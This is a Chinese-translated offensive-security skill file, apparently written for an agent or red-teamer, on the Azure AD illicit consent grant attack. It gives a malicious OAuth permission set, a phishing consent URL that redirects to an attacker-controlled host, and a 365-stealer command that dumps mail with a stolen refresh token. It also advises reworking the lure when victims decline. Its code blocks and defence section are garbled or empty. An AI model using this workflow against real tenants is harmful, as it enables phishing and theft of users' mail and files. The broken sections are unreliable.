---
name: azure-ad-illicit-consent-grant
title: Azure AD 非法同意授权攻击
description: 利用 Azure Active Directory（Entra ID）中的非法同意授权（Illicit Consent Grant）。本技能涵盖构造恶意 OAuth 应用，诱骗受害者在无需提供密码或 MFA 的情况下授予宽泛权限（例如读取邮件、修改文件）。
platforms: [all]
severity_hint: 按实际影响评估（原难度：intermediate）
tags: [azure, entra-id, oauth, illicit-consent, phishing, cloud-pentesting]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/azure-ad-illicit-consent-grant/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# Azure AD 非法同意授权攻击

## 使用场景
- 在开展以云为重点的红队项目、且常规凭据钓鱼被强多因素认证（MFA）阻断时。
- 用于通过依赖 OAuth 刷新令牌（而非窃取的密码）维持对用户 Microsoft 365 数据（邮件、OneDrive）的隐蔽、持久访问。


## 前置条件
- 目标环境的授权范围与交战规则
- 攻击/分析平台上已安装适当的工具
- 理解目标技术栈与架构
- 已备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：注册恶意应用

```bash
# ```

### 阶段 2：定义作用域与权限

```json
// // {
  "requestedPermissions": [
    { "id": "Mail.ReadWrite", "type": "Scope" },
    { "id": "Files.ReadWrite.All", "type": "Scope" },
    { "id": "User.Read", "type": "Scope" }
  ]
}
```

### 阶段 3：构造同意链接（钓鱼诱饵）

```http
# # https://login.microsoftonline.com/common/oauth2/v2.0/authorize?
client_id=ATTACKER_APP_ID
&response_type=code
&redirect_uri=https://attacker-controlled-site.com/callback
&response_mode=query
&scope=Mail.ReadWrite%20Files.ReadWrite.All%20User.Read%20offline_access
&state=12345
```

### 阶段 4：收割令牌并访问数据

```bash
# python3 365-stealer.py --refresh-token [STOLEN_REFRESH_TOKEN] --dump-mail
```

#### 决策点 🔀
```mermaid
flowchart TD
    A[发送钓鱼链接 ] --> B{用户是否同意？ ]}
    B -->|是| C[收到授权码 ]
    B -->|否| D[修改话术 ]
    C --> E[换取令牌 ]
```

## 🔵 蓝队检测与防御
- **限制应用同意**：- **监控 Azure AD 审计日志**：**防御 OAuth 钓鱼**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
Azure AD 非法同意授权 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- Microsoft：[检测并修复非法同意授权](https://docs.microsoft.com/en-us/microsoft-365/security/office-365-security/detect-and-remediate-illicit-consent-grants)
- O365 Stealer：[GitHub 仓库](https://github.com/AlteredSecurity/365-Stealer)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/cloud-security/azure-ad-illicit-consent-grant/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
